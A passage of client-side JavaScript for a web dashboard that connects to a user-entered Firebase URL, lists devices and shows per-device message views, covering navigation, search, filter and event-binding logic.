    state.selectedId = null;
    state.sending = false;
    state.recipient = "";
    state.draft = "";
    state.rawMessages = {};
    state.messagesFor = null;
    state.messagesLoading = false;
    state.messagesError = "";
    state.msgLive = "idle";
    state.msgQuery = "";
    state.msgFilter = "all";
    state.msgLimit = 20;
    state.newMessageIds = new Set();
    state.expandedMsgKeys = new Set();
    updateBodyLock();
    renderList(false);
    renderDetail();
  }

  function closeDetail() {
    if (window.location.hash.indexOf("#device=") === 0) {
      if (history.state && history.state.device) {
        history.back();
        return;
      }
      history.replaceState(null, "", window.location.pathname + window.location.search);
    }
    closeDetailVisual();
  }

  function handlePopState() {
    const hash = window.location.hash;
    if (hash.indexOf("#device=") === 0) {
      const key = decodeURIComponent(hash.slice("#device=".length));
      if (deviceById(key)) {
        openDevice(key, { push: false });
        return;
      }
    }
    if (state.selectedId) closeDetailVisual();
  }

  /* ---------- App events ---------- */

  function resetFiltersAndSearch() {
    state.filter = "all";
    state.query = "";
    renderList(true);
    els.searchInput.focus();
  }

  function bindEvents() {
    els.connectForm.addEventListener("submit", function (event) {
      event.preventDefault();
      connectToFirebase(els.fbUrl.value);
    });

    els.fbUrl.addEventListener("input", clearConnectError);

    els.useDemoBtn.addEventListener("click", function () {
      els.fbUrl.value = DEMO_URL;
      clearConnectError();
      els.fbUrl.focus();
    });

    els.setupCancel.addEventListener("click", function () {
      if (!state.connected) return;
      hideSetup();
    });

    els.logoutBtn.addEventListener("click", function () {
      logOutOfFirebase();
    });

    els.dbBtn.addEventListener("click", function () {
      if (state.connecting) return;
      logOutOfFirebase();
    });

    els.searchInput.addEventListener("input", function () {
      state.query = els.searchInput.value;
      renderList(true);
    });

    els.searchInput.addEventListener("keydown", function (event) {
      if (event.key === "Escape" && state.query) {
        event.preventDefault();
        state.query = "";
        renderList(true);
      }
    });

    els.clearSearch.addEventListener("click", function () {
      state.query = "";
      renderList(true);
      els.searchInput.focus();
    });

    document.querySelectorAll(".filter-btn").forEach(function (button) {
      button.addEventListener("click", function () {
        state.filter = button.getAttribute("data-filter") || "all";
        renderList(true);
      });
    });

    els.deviceList.addEventListener("click", function (event) {
      const card = event.target.closest(".device-card");
      if (!card) return;
      openDevice(card.getAttribute("data-device-key"));
    });

    els.resetFilters.addEventListener("click", resetFiltersAndSearch);
    els.refreshBtn.addEventListener("click", refreshDevices);
    els.refreshBtn.addEventListener("animationend", function () {
      els.refreshBtn.classList.remove("is-spinning");
    });

    window.addEventListener("popstate", handlePopState);

    const onLayoutChange = function () {
      if (MOBILE_QUERY.matches) {
        if (els.app.classList.contains("detail-open")) els.app.classList.remove("detail-open");
        if (window.location.hash.indexOf("#device=") === 0) {
          history.replaceState(null, "", window.location.pathname + window.location.search);
        }
      }
      updateBodyLock();
    };

    if (typeof MOBILE_QUERY.addEventListener === "function") {
      MOBILE_QUERY.addEventListener("change", onLayoutChange);
    } else if (typeof MOBILE_QUERY.addListener === "function") {
      MOBILE_QUERY.addListener(onLayoutChange);
    }
  }

  /* ---------- Start ---------- */

  function init() {
    bindEvents();

    // Always start on the landing page. The user enters a Firebase URL and clicks Connect.
    els.fbUrl.value = "";
    els.app.hidden = true;
    hideLoader();
    showSetup(false);
    window.scrollTo(0, 0);
  }

  init();
})();
